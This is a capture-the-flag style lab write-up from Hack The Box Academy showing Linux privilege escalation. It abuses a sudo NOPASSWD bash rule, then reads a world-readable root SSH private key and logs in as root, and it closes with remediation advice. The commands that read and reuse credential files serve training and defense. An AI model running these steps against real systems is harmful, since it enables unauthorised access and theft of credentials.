# 🛡️ HTB Academy — Getting Started: Privilege Escalation (Section 844)

* **Platform:** Hack The Box Academy
* **Module:** Getting Started (`Module 77` — `Section 844`)
* **Category:** Linux Privilege Escalation
* **Difficulty:** Tier 0 / Fundamental
* **Status:** ✅ Completed

---

## 📋 Metadata & Attack Summary

| Attribute | Details |
| :--- | :--- |
| **Module** | Getting Started (`Module 77` — `Section 844`) |
| **Target OS** | Linux |
| **Initial Access** | SSH (`user1`) |
| **Privilege Escalation Vectors** | `sudo` Misconfiguration (`NOPASSWD: /bin/bash`), World-Readable SSH Private Key (`/root/.ssh/id_rsa`) |
| **MITRE ATT&CK** | `T1548.003` (Sudo and Sudo Caching), `T1552.004` (Private Keys) |

### Executive Summary
This walkthrough covers escalating privileges from a low-privileged user (`user1`) to `user2`, and ultimately to `root` on a Linux target. The attack chain relies on two classic misconfigurations:
1. **Overly permissive `sudo` rights** allowing `user1` to execute `/bin/bash` as `user2` without a password.
2. **Improper file permissions** (`644`) on `/root/.ssh/id_rsa`, allowing `user2` to read the `root` user's private SSH key and authenticate directly as `root`.

---

## 🔍 Step 1: Initial Access

Connect to the target instance via SSH using the provided `user1` credentials and custom port:

```bash
ssh user1@<TARGET_IP> -p <TARGET_PORT>
```

Verify the current user context and group memberships:

```bash
id
whoami
```

> 📸 *[Screenshot Placeholder: Initial SSH login as `user1` — save to `./assets/01-initial-access.png`]*

---

## ⚡ Step 2: Horizontal Privilege Escalation (`user1` → `user2`)

### 1. Enumerate Sudo Privileges
Check what commands `user1` is permitted to run via `sudo`:

```bash
sudo -l
```

**Output:**
```text
Matching Defaults entries for user1 on target:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

User user1 may run the following commands on target:
    (user2 : user2) NOPASSWD: /bin/bash
```

### 2. Spawn a Shell as `user2`
Because `user1` can run `/bin/bash` as `user2` without a password, we can immediately switch user contexts:

```bash
sudo -u user2 /bin/bash
```

Verify the new user context and capture the user flag:

```bash
whoami
# Output: user2

cat /home/user2/flag.txt
# Flag: HTB{<REDACTED_USER_FLAG>}
```

> 📸 *[Screenshot Placeholder: `sudo -l` output and reading `/home/user2/flag.txt` — save to `./assets/02-user2-flag.png`]*

---

## 👑 Step 3: Vertical Privilege Escalation (`user2` → `root`)

### 1. Enumerate Sensitive Directories & SSH Keys
While enumerating accessible directories on the system, inspect `/root/.ssh`:

```bash
ls -la /root/.ssh
```

**Output:**
```text
total 16
drwx------ 2 root root 4096 ... .
drwx------ 1 root root 4096 ... ..
-rw-r--r-- 1 root root 2602 ... id_rsa
-rw-r--r-- 1 root root  569 ... id_rsa.pub
```

The `id_rsa` private key has `644` (`-rw-r--r--`) permissions, making it world-readable.

### 2. Extract and Format the Private Key
Display the full contents of the private key—including the `-----BEGIN OPENSSH PRIVATE KEY-----` header and `-----END OPENSSH PRIVATE KEY-----` footer:

```bash
cat /root/.ssh/id_rsa
```

On your **local attacker machine (Pwnbox)**, save the key cleanly using `cat` with an `EOF` block (or Vim with `:set paste` to prevent line-wrapping corruption):

```bash
cat << 'EOF' > id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
<PASTE_KEY_BODY_HERE>
-----END OPENSSH PRIVATE KEY-----
EOF
```

### 3. Fix Key Permissions & Authenticate as `root`
SSH rejects private keys that are readable by other users (`UNPROTECTED PRIVATE KEY FILE!`). Restrict permissions on `id_rsa` to owner read/write only (`600`), then connect as `root`:

```bash
chmod 600 id_rsa
ssh root@<TARGET_IP> -p <TARGET_PORT> -i id_rsa
```

Verify root privileges and retrieve the final flag:

```bash
whoami
# Output: root

cat /root/flag.txt
# Flag: HTB{<REDACTED_ROOT_FLAG>}
```

> 📸 *[Screenshot Placeholder: Root shell access and `/root/flag.txt` — save to `./assets/03-root-flag.png`]*

---

## 🐛 Troubleshooting & Lessons Learned

* **`Load key "id_rsa": error in libcrypto`:** This occurs if the OpenSSH header/footer lines are missing, if Windows CRLF (`\r`) line endings are introduced during copy-paste, or if there is no trailing newline at the end of the file. Using `cat << 'EOF' > id_rsa` or `:set paste` in Vim prevents formatting corruption.
* **Local vs. Target Execution:** Always save the extracted `id_rsa` file on your local attacking machine rather than inside the compromised shell, as outbound/loopback SSH connections from inside the container can hang or time out.

---

## 🛡️ Remediation

1. **Restrict Sudoers Entries:** Remove unnecessary `NOPASSWD` rules from `/etc/sudoers` (`visudo`) and avoid granting users `sudo` access to interactive shells (`/bin/bash`, `/bin/sh`) or binaries capable of shell escapes.
2. **Enforce Strict SSH Key Permissions:** Ensure `/root` and `/root/.ssh` are set to `700` (`drwx------`) and all private keys (`id_rsa`) are strictly set to `600` (`-rw-------`).
